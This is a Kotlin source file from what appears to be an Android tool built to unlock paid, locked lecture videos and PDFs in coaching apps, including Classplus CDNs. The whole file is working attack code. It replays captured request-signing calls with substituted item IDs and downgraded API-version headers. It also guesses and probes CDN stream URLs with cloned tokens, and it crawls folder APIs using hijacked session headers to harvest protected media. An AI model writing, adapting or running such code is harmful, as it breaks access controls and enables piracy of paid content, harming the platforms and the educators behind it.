package com.sniper.bubble

import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.net.URI
import java.net.URLEncoder
import java.util.ArrayDeque
import java.util.concurrent.TimeUnit

object ShadowProbeEngine {
    private val http = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .followRedirects(true)
        .build()

    private val videoUrlRe = Regex("https?://[^\\s\"'<>\\\\]+\\.(?:m3u8|mpd|mp4)(?:\\?[^\\s\"'<>\\\\]*)?", RegexOption.IGNORE_CASE)
    private val pdfUrlRe = Regex("https?://[^\\s\"'<>\\\\]+\\.pdf(?:\\?[^\\s\"'<>\\\\]*)?", RegexOption.IGNORE_CASE)

    private data class DemoBlueprint(val scheme: String, val host: String, val suffix: String, val query: String)

    private fun parseDemoBlueprint(demoUrl: String): DemoBlueprint? {
        if (!demoUrl.startsWith("http")) return null
        return try {
            val u = URI(demoUrl)
            val parts = (u.rawPath ?: "").split("/").filter { it.isNotBlank() }
            val suffix = when {
                parts.size >= 2 && parts[parts.size - 2].lowercase() in listOf("hls", "dash", "stream", "video", "vod") ->
                    "${parts[parts.size - 2]}/${parts.last()}"
                parts.isNotEmpty() -> parts.last()
                else -> "master.m3u8"
            }
            DemoBlueprint(u.scheme ?: "https", u.host ?: return null, suffix, u.rawQuery ?: "")
        } catch (_: Exception) {
            null
        }
    }

    private fun deriveCdnCandidates(thumbUrl: String, bp: DemoBlueprint?): List<Pair<String, String>> {
        val clean = thumbUrl.substringBefore("?").trim()
        val lastSlash = clean.lastIndexOf('/')
        if (lastSlash <= 8) return emptyList()
        val baseDir = clean.substring(0, lastSlash)
        val u = try { URI(baseDir) } catch (_: Exception) { return emptyList() }
        val host = (u.host ?: "").lowercase()
        val path = (u.rawPath ?: "").trimEnd('/')

        val list = ArrayList<Pair<String, String>>()
        val seen = HashSet<String>()
        fun push(tag: String, url: String) {
            if (seen.add(url)) list.add(tag to url)
        }

        if (bp != null) {
            val q = if (bp.query.isNotBlank()) "?${bp.query}" else ""
            if (q.isNotBlank()) {
                push("wildcard_same", "$baseDir/${bp.suffix}$q")
                if (bp.host.lowercase() != host) {
                    push("wildcard_host", "${bp.scheme}://${bp.host}$path/${bp.suffix}$q")
                    push("wildcard_proxy", "${bp.scheme}://${bp.host}/$host$path/${bp.suffix}$q")
                }
            }
            push("demo_same", "$baseDir/${bp.suffix}")
            if (bp.host.lowercase() != host) {
                push("demo_host", "${bp.scheme}://${bp.host}$path/${bp.suffix}")
            }
        }
        push("master", "$baseDir/master.m3u8")
        push("index", "$baseDir/index.m3u8")
        push("hls_master", "$baseDir/hls/master.m3u8")

        if (host.contains("akamai-cdn.classplusapp.com")) {
            push("cp_mediacdn", "https://media-cdn.classplusapp.com$path/master.m3u8")
            push("cp_tencdn", "https://tencdn.classplusapp.com$path/master.m3u8")
        } else if (host.contains("media-cdn.classplusapp.com")) {
            push("cp_akamai", "https://akamai-cdn.classplusapp.com$path/master.m3u8")
        }
        return list
    }

    private fun replaySignerWithOverrides(
        bp: SignerBlueprint,
        candidateUrl: String = "",
        itemId: String = "",
        apiVersionOverride: String? = null
    ): String {
        return try {
            var targetUrl = bp.url
            var targetBody = bp.body

            if (candidateUrl.isNotBlank()) {
                val enc = URLEncoder.encode(candidateUrl, "UTF-8")
                targetUrl = if (targetUrl.contains("url=")) {
                    targetUrl.replace(Regex("([?&]url=)[^&]+"), "$1$enc")
                } else {
                    val sep = if (targetUrl.contains("?")) "&" else "?"
                    "${targetUrl}${sep}url=$enc"
                }
            } else if (itemId.isNotBlank()) {
                targetUrl = targetUrl.replace(
                    Regex("([?&](?:contentId|videoId|lessonId|lectureId|id)=)[^&]+", RegexOption.IGNORE_CASE),
                    "$1$itemId"
                )
                if (targetBody.startsWith("{")) {
                    val jb = JSONObject(targetBody)
                    for (k in listOf("contentId", "videoId", "lessonId", "lectureId", "id")) {
                        if (jb.has(k)) {
                            jb.put(k, itemId)
                            break
                        }
                    }
                    targetBody = jb.toString()
                }
            }

            val reqBuilder = Request.Builder().url(targetUrl)
            bp.headers.forEach { (k, v) -> reqBuilder.header(k, v) }
            if (apiVersionOverride != null) {
                reqBuilder.header("api-version", apiVersionOverride)
            }
            if (bp.method.equals("POST", true)) {
                reqBuilder.post(targetBody.toRequestBody("application/json".toMediaType()))
            } else {
                reqBuilder.get()
            }

            http.newCall(reqBuilder.build()).execute().use { resp ->
                if (!resp.isSuccessful) return ""
                val text = (resp.body?.string() ?: "").replace("\\/", "/").replace("\\u0026", "&")
                videoUrlRe.find(text)?.value ?: ""
            }
        } catch (_: Exception) {
            ""
        }
    }

    private fun isPlayableStream(url: String): Boolean {
        return try {
            val req = Request.Builder()
                .url(url)
                .header("User-Agent", "Mozilla/5.0")
                .header("Range", "bytes=0-1024")
                .get()
                .build()
            http.newCall(req).execute().use { resp ->
                if (!resp.isSuccessful) return false
                val ct = (resp.header("Content-Type") ?: "").lowercase()
                val body = resp.body?.string()?.take(500) ?: ""
                body.contains("#EXTM3U") || ct.contains("mpegurl") || ct.contains("video")
            }
        } catch (_: Exception) {
            false
        }
    }

    /**
     * 5-VECTOR SERVER-SIDE ASSAULT ENGINE (On-Device)
     */
    fun runServerSideAssault(): String {
        val locked = CapturedStore.lockedCandidates.toList()
        if (locked.isEmpty()) {
            return "0 locked items! Pehle coaching app mein locked batch/folder kholein."
        }
        val demoBp = parseDemoBlueprint(CapturedStore.demoStreamUrl)
        val signerBp = CapturedStore.signerBlueprint
        val legacyVersions = listOf(null, "28", "24", "20", "18")

        var winningVector: String? = null
        var winningVer: String? = null
        var unlocked = 0

        for (cand in locked) {
            var foundUrl = ""
            val cdnOpts = deriveCdnCandidates(cand.thumbUrl, demoBp)

            // Vector A: Signer Blueprint Replay + API-Version Downgrade (by itemId)
            if (signerBp != null && cand.itemId.isNotBlank() && (winningVector == null || winningVector == "SIGNER_ID")) {
                val vers = if (winningVer != null) listOf(winningVer) else legacyVersions
                for (v in vers) {
                    val signed = replaySignerWithOverrides(signerBp, itemId = cand.itemId, apiVersionOverride = v)
                    if (signed.isNotBlank() && isPlayableStream(signed)) {
                        foundUrl = signed
                        winningVector = "SIGNER_ID"
                        winningVer = v
                        break
                    }
                }
            }

            // Vector B: Signer Blueprint Replay with Thumbnail-derived CDN URL + API-Version Downgrade
            if (foundUrl.isBlank() && signerBp != null && (winningVector == null || winningVector == "SIGNER_URL")) {
                for ((_, cUrl) in cdnOpts.take(4)) {
                    val vers = if (winningVer != null) listOf(winningVer) else listOf(null, "28", "22")
                    for (v in vers) {
                        val signed = replaySignerWithOverrides(signerBp, candidateUrl = cUrl, apiVersionOverride = v)
                        if (signed.isNotBlank() && isPlayableStream(signed)) {
                            foundUrl = signed
                            winningVector = "SIGNER_URL"
                            winningVer = v
                            break
                        }
                    }
                    if (foundUrl.isNotBlank()) break
                }
            }

            // Vector C: Direct CDN Edge Mirror & Wildcard Token Cloner
            if (foundUrl.isBlank()) {
                for ((tag, testUrl) in cdnOpts) {
                    if (winningVector != null && winningVector.startsWith("CDN:") && winningVector != "CDN:$tag") continue
                    if (isPlayableStream(testUrl)) {
                        foundUrl = testUrl
                        winningVector = "CDN:$tag"
                        break
                    }
                }
            }

            if (foundUrl.isNotBlank()) {
                val added = CapturedStore.addItem(
                    title = "🔓 ${cand.title}",
                    url = foundUrl,
                    kind = "video",
                    headers = CapturedStore.latestHeaders.toMap(),
                    folder = cand.folder,
                    itemId = cand.itemId
                )
                if (added) unlocked++
            }
        }

        return if (unlocked > 0) {
            "ASSAULT SUCCESS! $unlocked/${locked.size} unlocked via $winningVector (v=${winningVer ?: "orig"})!"
        } else {
            "Assault (${locked.size} probed): Strict server DB lock active — Ghost Recorder ya Cloud Assault try karein."
        }
    }

    /**
     * PHONE-SIDE GHOST CRAWLER:
     * Captured Batch API + Phone ke live headers se recursively saare subfolders, videos aur PDFs kheenchta hai.
     */
    fun runPhoneGhostCrawler(): String {
        val apis = CapturedStore.items.filter { it.kind == "api" }
        if (apis.isEmpty()) {
            return "Koi Batch API capture nahi hui! Pehle coaching app mein batch ka 1 page kholein."
        }

        val startUrl = apis.last().url
        val folderKey = listOf("folderId", "folder_id", "chapterId", "sectionId", "subjectId", "topicId")
            .firstOrNull { startUrl.contains("$it=", true) } ?: "folderId"

        val visited = HashSet<String>()
        val queue = ArrayDeque<Pair<String, String>>()
        queue.add(startUrl to CapturedStore.currentFolderHint)

        var crawledCalls = 0
        var newFound = 0

        while (queue.isNotEmpty() && crawledCalls < 30) {
            val (curUrl, folderLabel) = queue.removeFirst()
            if (!visited.add(curUrl)) continue
            crawledCalls++

            val rb = Request.Builder().url(curUrl)
            CapturedStore.latestHeaders.forEach { (k, v) -> rb.header(k, v) }
            try {
                http.newCall(rb.build()).execute().use { resp ->
                    if (!resp.isSuccessful) return@use
                    val body = (resp.body?.string() ?: "").replace("\\/", "/").replace("\\u0026", "&")

                    // Extract direct video & PDF links
                    for (vm in videoUrlRe.findAll(body)) {
                        if (CapturedStore.addItem("Crawl Video #${CapturedStore.items.size + 1}", vm.value, "video", CapturedStore.latestHeaders.toMap(), folder = folderLabel)) {
                            newFound++
                        }
                    }
                    for (pm in pdfUrlRe.findAll(body)) {
                        if (CapturedStore.addItem("Crawl PDF #${CapturedStore.items.size + 1}", pm.value, "pdf", CapturedStore.latestHeaders.toMap(), folder = folderLabel)) {
                            newFound++
                        }
                    }

                    // Parse JSON for subfolders + named videos/locked thumbs
                    if (body.trimStart().startsWith("{") || body.trimStart().startsWith("[")) {
                        val rootAny = if (body.trimStart().startsWith("{")) JSONObject(body) else JSONArray(body)
                        walkJsonForCrawl(rootAny, startUrl, folderKey, folderLabel, queue, visited) { newFound++ }
                    }
                }
            } catch (_: Exception) {}
        }
        return "Ghost Crawl Done! $crawledCalls folders scanned, +$newFound naye items Vault mein add hue."
    }

    private fun walkJsonForCrawl(
        node: Any?,
        templateUrl: String,
        folderKey: String,
        folderPrefix: String,
        queue: ArrayDeque<Pair<String, String>>,
        visited: Set<String>,
        onAdded: () -> Unit,
        depth: Int = 0
    ) {
        if (node == null || depth > 10) return
        when (node) {
            is JSONObject -> {
                val name = node.optString("name", "").ifBlank { node.optString("title", "") }.trim()
                val id = node.optString("id", "").ifBlank { node.optString("folderId", "") }.trim()
                val ctype = node.optInt("contentType", -1)
                val isFolder = (ctype == 1) || node.optBoolean("isFolder", false) ||
                    node.optString("type", "").lowercase() in listOf("folder", "chapter", "subject", "module", "section")

                if (isFolder && id.isNotBlank()) {
                    val nextUrl = if (templateUrl.contains("$folderKey=", true)) {
                        templateUrl.replace(Regex("([?&]$folderKey=)[^&]+", RegexOption.IGNORE_CASE), "$1$id")
                    } else {
                        val sep = if (templateUrl.contains("?")) "&" else "?"
                        "$templateUrl${sep}$folderKey=$id"
                    }
                    if (!visited.contains(nextUrl)) {
                        val nextLabel = if (name.isNotBlank()) "$folderPrefix / $name".trim(' ', '/') else folderPrefix
                        queue.add(nextUrl to nextLabel)
                    }
                }

                val url = node.optString("url", "").trim()
                val thumb = node.optString("thumbnailUrl", "").ifBlank { node.optString("thumbnail", "") }.trim()
                if (url.startsWith("http") && videoUrlRe.containsMatchIn(url)) {
                    if (CapturedStore.addItem(name.ifBlank { "Lecture" }, url, "video", CapturedStore.latestHeaders.toMap(), folder = folderPrefix, itemId = id)) {
                        onAdded()
                    }
                } else if (ctype == 2 && thumb.startsWith("http")) {
                    CapturedStore.addLockedCandidate(folderPrefix, name.ifBlank { "Locked Lecture" }, thumb, id)
                }

                val keys = node.keys()
                while (keys.hasNext()) {
                    walkJsonForCrawl(node.opt(keys.next()), templateUrl, folderKey, folderPrefix, queue, visited, onAdded, depth + 1)
                }
            }
            is JSONArray -> {
                for (i in 0 until node.length()) {
                    walkJsonForCrawl(node.opt(i), templateUrl, folderKey, folderPrefix, queue, visited, onAdded, depth + 1)
                }
            }
        }
    }
}
